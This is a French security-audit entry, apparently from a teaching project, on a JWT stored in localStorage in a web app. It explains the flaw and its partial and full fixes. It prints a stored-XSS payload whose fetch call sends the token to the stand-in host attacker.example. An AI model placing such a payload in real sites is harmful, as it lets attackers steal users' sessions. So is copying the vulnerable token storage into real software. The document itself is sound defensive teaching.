# VULN-11 — Token JWT stocké en `localStorage`

**Fichier :** `frontend/src/lib/auth.ts`

## Cause

```ts
// vulnerable + secure
export function saveSession(token: string, user: User) {
  localStorage.setItem("garagehub_token", token);
  localStorage.setItem("garagehub_user", JSON.stringify(user));
}
```

Le `localStorage` est accessible à tout JS exécuté sur le domaine (y compris du JS injecté via XSS).

## Démonstration

Cf. **VULN-05** pour le chaînage complet :

```js
// Payload injecté via XSS Stored sur un commentaire d'ordre
<img src=x onerror="fetch('http://attacker.example/steal?token=' + localStorage.getItem('garagehub_token'))">
```

→ Le token JWT est exfiltré dès qu'un utilisateur ouvre l'ordre contenant le commentaire piégé.

### Inspection manuelle

DevTools du navigateur (F12) → onglet **Application** → **Local Storage** → `http://localhost:3000`.

```
Key                | Value
-------------------+----------------------------------------------------------
garagehub_token    | eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6Mywi...
garagehub_user     | {"id":3,"email":"admin@test.local","isAdmin":true,...}
```

## Réponse sécurisée (branche `secure`) — correction partielle assumée

La branche `secure` **conserve** le stockage en `localStorage`. La correction principale est la **suppression du vecteur XSS** (cf. VULN-05) : sans XSS, aucun JS tiers ne peut lire le `localStorage`.

Défense en profondeur ajoutée par Helmet sur secure :

```http
Content-Security-Policy: default-src 'none'; frame-ancestors 'none'; base-uri 'none'
```

Si un XSS était accidentellement réintroduit, la CSP `default-src 'none'` bloquerait tout `fetch()` vers `attacker.example`.

### Correction complète (non appliquée — cf. SECURITY_AUDIT.md §9)

Pour fermer définitivement ce vecteur :
1. Backend : émettre le token dans un cookie `Set-Cookie: token=...; HttpOnly; Secure; SameSite=Strict` au lieu du body JSON.
2. Backend : implémenter une protection CSRF (header `X-CSRF-Token` ou pattern double-submit).
3. Frontend : retirer `saveSession`, laisser le navigateur gérer le cookie automatiquement.

Cette refonte impacte le flux d'auth dans son ensemble et a été laissée hors-scope pour rester focus sur la démonstration pédagogique des 10 autres failles.

## Capture (optionnel)

> `screenshots/vuln-11-localstorage-devtools.png`.
